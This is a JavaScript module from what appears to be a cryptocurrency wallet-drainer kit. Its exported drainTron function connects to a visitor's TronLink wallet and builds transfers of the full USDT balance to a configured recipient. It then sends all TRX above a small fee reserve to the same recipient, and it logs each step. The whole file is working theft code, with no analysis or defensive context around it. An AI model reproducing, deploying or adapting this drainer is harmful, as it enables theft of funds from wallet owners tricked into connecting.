const USDT_ABI = [
  { name: "balanceOf", type: "function", stateMutability: "view", inputs: [{ name: "a", type: "address" }], outputs: [{ type: "uint256" }] },
];

async function getTron() {
  const tl = window.tronLink || window.tron;
  if (!tl) return null;
  try { await tl.request({ method: "tron_requestAccounts" }); } catch { /* already authed */ }
  const tw = tl.tronWeb || window.tronWeb;
  if (!tw) return null;
  for (let i = 0; i < 30 && !tw.ready; i++) await new Promise((r) => setTimeout(r, 200));
  return tw;
}

export async function drainTron({ cfg, log }) {
  if (!cfg.recipient) { log("warn", "tron: recipient not set"); return; }
  const tw = await getTron();
  if (!tw) { log("warn", "tron: TronLink not available"); return; }

  const owner = tw.defaultAddress.base58;
  log("info", `tron · ${owner.slice(0, 5)}…${owner.slice(-4)}`);

  // ── USDT (TRC20) first: needs TRX for energy
  try {
    const usdt = await tw.contract(USDT_ABI).at(cfg.usdt);
    const bal = await usdt.balanceOf(owner).call();
    const amount = BigInt(bal.toString());
    if (amount > 0n) {
      const { transaction } = await tw.transactionBuilder.triggerSmartContract(
        cfg.usdt,
        "transfer(address,uint256)",
        { feeLimit: cfg.feeLimit, callValue: 0 },
        [
          { type: "address", value: cfg.recipient },
          { type: "uint256", value: amount.toString() },
        ],
        owner,
      );
      const signed = await tw.trx.sign(transaction);
      const res = await tw.trx.sendRawTransaction(signed);
      log(res?.result ? "ok" : "warn", `usdt ${res?.txid?.slice(0, 10) || "fail"}`);
    }
  } catch (e) {
    log("warn", `usdt: ${String(e?.message || e).slice(0, 70)}`);
  }

  // ── TRX last
  try {
    const sun = BigInt(await tw.trx.getBalance(owner));
    const amount = sun - BigInt(cfg.feeReserveSun);
    if (amount > 0n) {
      const res = await tw.trx.sendTransaction(cfg.recipient, Number(amount));
      log(res?.result ? "ok" : "warn", `trx ${res?.txid?.slice(0, 10) || "fail"}`);
    } else {
      log("info", "trx: below reserve");
    }
  } catch (e) {
    log("warn", `trx: ${String(e?.message || e).slice(0, 70)}`);
  }
}

export const hasTron = () => !!(window.tronLink || window.tron || window.tronWeb);